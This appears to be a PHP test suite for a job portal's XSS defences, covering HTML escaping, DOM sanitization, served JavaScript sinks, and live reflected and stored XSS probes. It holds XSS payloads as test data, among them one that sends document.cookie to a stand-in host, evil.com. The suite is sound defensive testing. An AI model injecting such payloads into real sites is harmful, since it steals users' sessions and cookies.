<?php
/**
 * Test Suite: XSS Sanitization & DOM Injection Defense (Behavioral & Live HTTP Suite)
 * Verifies server-side HTML escaping (e()), DOM-based rich text sanitization (sanitizeHtml(),
 * renderRichContent()), live HTTP reflected/stored XSS neutralizing, and served client JS sinks.
 */

declare(strict_types=1);

if (!defined('TESTING')) {
    define('TESTING', true);
}
if (!defined('IN_UNIT_TEST')) {
    define('IN_UNIT_TEST', true);
}

require_once __DIR__ . '/../../vendor/autoload.php';
require_once __DIR__ . '/../Support/SelfContainedTestBootstrap.php';
\Tests\Support\SelfContainedTestBootstrap::prepareEnvironment();

require_once __DIR__ . '/../../app/Config/constants.php';
require_once __DIR__ . '/../../app/Config/database.php';
\Tests\Support\SelfContainedTestBootstrap::ensureReady();

require_once __DIR__ . '/../../app/Core/helpers.php';
require_once __DIR__ . '/../../app/Core/Helpers/SecurityHelpers.php';
require_once __DIR__ . '/../../app/Core/Helpers/ViewHelpers.php';

$totalTests = 0;
$passedTests = 0;
$failedTests = 0;

function runTest(string $name, callable $test): void {
    global $totalTests, $passedTests, $failedTests;
    $totalTests++;
    echo "[TEST {$totalTests}] {$name}... ";
    try {
        $result = $test();
        if ($result === true) {
            echo "PASSED\n";
            $passedTests++;
        } else {
            echo "FAILED (" . ($result ?: 'Assertion failed') . ")\n";
            $failedTests++;
        }
    } catch (\Throwable $e) {
        echo "FAILED (Exception: " . $e->getMessage() . ")\n";
        $failedTests++;
    }
}

echo "====================================================================\n";
echo "   NEXHIRE - XSS & DOM SANITIZATION BEHAVIORAL SUITE                \n";
echo "====================================================================\n\n";

$serverInfo = \Tests\Support\SelfContainedTestBootstrap::ensureHttpServer('127.0.0.1', 8000);
$baseUrl = $serverInfo['baseUrl'];
$db = getDB();

// TEST 1: Server-Side Base HTML Escaping (e())
runTest("e() helper encodes HTML entities and handles quotes/slashes", function () {
    $payload = '<script>alert("XSS & \'attack\'")</script>';
    $escaped = e($payload);

    if (strpos($escaped, '<script>') !== false) {
        return "Unescaped <script> tag remained: {$escaped}";
    }
    if (strpos($escaped, '&lt;script&gt;') === false) {
        return "Tag was not encoded to &lt;script&gt;: {$escaped}";
    }
    if (strpos($escaped, '&quot;') === false && strpos($escaped, '&#034;') === false && strpos($escaped, '&apos;') === false && strpos($escaped, '&#039;') === false) {
        return "Quotes were not entity-encoded: {$escaped}";
    }
    return true;
});

// TEST 2: DOM-based sanitizeHtml() Neutralizes Malicious Payloads
runTest("sanitizeHtml() strips <script>, <iframe>, and event handlers", function () {
    $payloads = [
        '<script>alert(1)</script>',
        '<img src="valid.png" onerror="alert(1)">',
        '<iframe src="https://evil.com"></iframe>',
        '<a href="javascript:alert(1)">Click Me</a>',
        '<div onmouseover="alert(\'hover\')">Hover me</div>',
        '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Payload</a>',
    ];

    foreach ($payloads as $input) {
        $sanitized = sanitizeHtml($input);
        if (stripos($sanitized, '<script') !== false) return "Script tag detected in output: {$sanitized}";
        if (stripos($sanitized, 'onerror') !== false) return "onerror handler remained: {$sanitized}";
        if (stripos($sanitized, '<iframe') !== false) return "iframe tag remained: {$sanitized}";
        if (stripos($sanitized, 'javascript:') !== false) return "javascript: URI remained: {$sanitized}";
        if (stripos($sanitized, 'onmouseover') !== false) return "onmouseover handler remained: {$sanitized}";
        if (stripos($sanitized, 'data:text') !== false) return "data URI remained: {$sanitized}";
    }
    return true;
});

// TEST 3: sanitizeHtml() Preserves Safe Formatting
runTest("sanitizeHtml() preserves safe tags and standard links", function () {
    $safeHtml = '<p>This is <strong>bold</strong> and <em>italic</em>.</p><ul><li>First item</li><li>Second item</li></ul><p><a href="https://example.com/jobs" target="_blank" rel="noopener">Safe Link</a></p>';
    $sanitized = sanitizeHtml($safeHtml);

    if (stripos($sanitized, '<p>') === false || stripos($sanitized, '<strong>bold</strong>') === false) {
        return "Safe paragraph/strong tags corrupted: {$sanitized}";
    }
    if (stripos($sanitized, '<ul>') === false || stripos($sanitized, '<li>First item</li>') === false) {
        return "Safe list tags corrupted: {$sanitized}";
    }
    if (stripos($sanitized, 'href="https://example.com/jobs"') === false) {
        return "Safe external link corrupted: {$sanitized}";
    }
    return true;
});

// TEST 4: renderRichContent() delegates to sanitizeHtml() and neutralizes attacks
runTest("renderRichContent() executes DOM-based sanitization and protects job descriptions", function () {
    $maliciousDesc = '<p>Great opportunity!</p><script>fetch("https://evil.com/steal?c="+document.cookie)</script><img src="x" onerror="alert(document.domain)">';
    $rendered = renderRichContent($maliciousDesc);

    if (stripos($rendered, '<script') !== false) return "renderRichContent() permitted <script>";
    if (stripos($rendered, 'onerror') !== false) return "renderRichContent() permitted onerror";
    if (stripos($rendered, 'Great opportunity!') === false) return "renderRichContent() lost clean text";
    return true;
});

// TEST 5: Served /js/app.js Escapes Toast and Loading Sinks
runTest("Served /js/app.js escapes title, message, loadingText, and embeds DOMPurify", function () use ($baseUrl) {
    $res = \Tests\Support\SelfContainedTestBootstrap::httpRequest($baseUrl, '/js/app.js');
    if ($res['code'] !== 200) {
        return "Served /js/app.js returned HTTP {$res['code']}";
    }
    $appJs = $res['body'];
    if (!str_contains($appJs, 'escapeHtml(title)')) return "showToast does not escape title";
    if (!str_contains($appJs, 'escapeHtml(message)')) return "showToast does not escape message";
    if (!str_contains($appJs, 'window.DOMPurify')) return "DOMPurify client-side sanitizer missing";
    if (!str_contains($appJs, '${escapeHtml(loadingText)}')) return "setButtonLoading does not escape loadingText";
    return true;
});

// TEST 6: Served /js/resume-builder.js Escapes Repeater Cards
runTest("Served /js/resume-builder.js escapes repeater cards and parsing output", function () use ($baseUrl) {
    $res = \Tests\Support\SelfContainedTestBootstrap::httpRequest($baseUrl, '/js/resume-builder.js');
    if ($res['code'] !== 200) {
        return "Served /js/resume-builder.js returned HTTP {$res['code']}";
    }
    $builderJs = $res['body'];
    foreach ([
        '${escapeHTML(exp.company_name',
        '${escapeHTML(exp.designation',
        '${escapeHTML(edu.degree',
        '${escapeHTML(edu.institution',
        '${escapeHTML(s.skill_name',
        '${escapeHTML(proj.project_name',
        '${escapeHTML(cert.title',
        '${escapeHTML(item)}',
    ] as $token) {
        if (!str_contains($builderJs, $token)) {
            return "Missing escaped sink {$token}";
        }
    }
    return true;
});

// TEST 7: Live HTTP Reflected & Stored XSS Neutralization
runTest("Live HTTP /jobs search, /search, and /jobs/{slug} neutralize reflected & stored XSS", function () use ($baseUrl, $db) {
    $reflected1 = \Tests\Support\SelfContainedTestBootstrap::httpRequest($baseUrl, '/jobs?search=' . urlencode('<script>alert("refxss1")</script>'));
    if ($reflected1['code'] !== 200) return "/jobs search returned HTTP {$reflected1['code']}";
    if (str_contains($reflected1['body'], '<script>alert("refxss1")</script>')) {
        return "Unescaped reflected XSS script emitted on /jobs";
    }

    $reflected2 = \Tests\Support\SelfContainedTestBootstrap::httpRequest($baseUrl, '/search?q=' . urlencode('"/><img src=x onerror=alert(999)>'));
    if ($reflected2['code'] !== 200) return "/search returned HTTP {$reflected2['code']}";
    if (str_contains($reflected2['body'], '<img src=x onerror=alert(999)>')) {
        return "Unescaped reflected XSS img tag emitted on /search";
    }

    $recId = (int)($db->query("SELECT id FROM users WHERE role = 'recruiter' LIMIT 1")->fetchColumn() ?: 1);
    $compId = (int)($db->query("SELECT id FROM companies WHERE deleted_at IS NULL LIMIT 1")->fetchColumn() ?: 1);
    $catId = (int)($db->query("SELECT id FROM job_categories LIMIT 1")->fetchColumn() ?: 1);
    $slug = 'xss-probe-job-' . bin2hex(random_bytes(4));
    $db->prepare("INSERT INTO jobs (company_id, recruiter_id, title, slug, description, category_id, city, work_type, job_type, salary_min, salary_max, status, approved_at, created_at, updated_at) VALUES (?, ?, ?, ?, ?, ?, 'Pune', 'remote', 'full_time', 500000, 900000, 'active', NOW(), NOW(), NOW())")
        ->execute([
            $compId,
            $recId,
            'Engineer <script>alert("storedTitle")</script>',
            $slug,
            '<p>Safe details</p><script>alert("storedDesc")</script><img src=x onerror=alert("storedImg")>',
            $catId,
        ]);
    $jobId = (int)$db->lastInsertId();
    try {
        $jobRes = \Tests\Support\SelfContainedTestBootstrap::httpRequest($baseUrl, '/jobs/' . $slug);
        if ($jobRes['code'] !== 200) return "/jobs/{$slug} returned HTTP {$jobRes['code']}";
        if (str_contains($jobRes['body'], '<script>alert("storedTitle")</script>')
            || str_contains($jobRes['body'], '<script>alert("storedDesc")</script>')
            || str_contains($jobRes['body'], 'onerror=alert("storedImg")')) {
            return "Unescaped stored XSS payload rendered on /jobs/{$slug}";
        }
        if (!str_contains($jobRes['body'], 'Safe details')) {
            return "Legitimate job description text missing on /jobs/{$slug}";
        }
    } finally {
        try { $db->prepare("DELETE FROM jobs WHERE id = ?")->execute([$jobId]); } catch (\Throwable $e) {}
    }
    return true;
});

echo "\n--------------------------------------------------------------------\n";
echo "Results: {$passedTests}/{$totalTests} Tests Passed. Failed: {$failedTests}\n";
echo "====================================================================\n";

exit($failedTests > 0 ? 1 : 0);
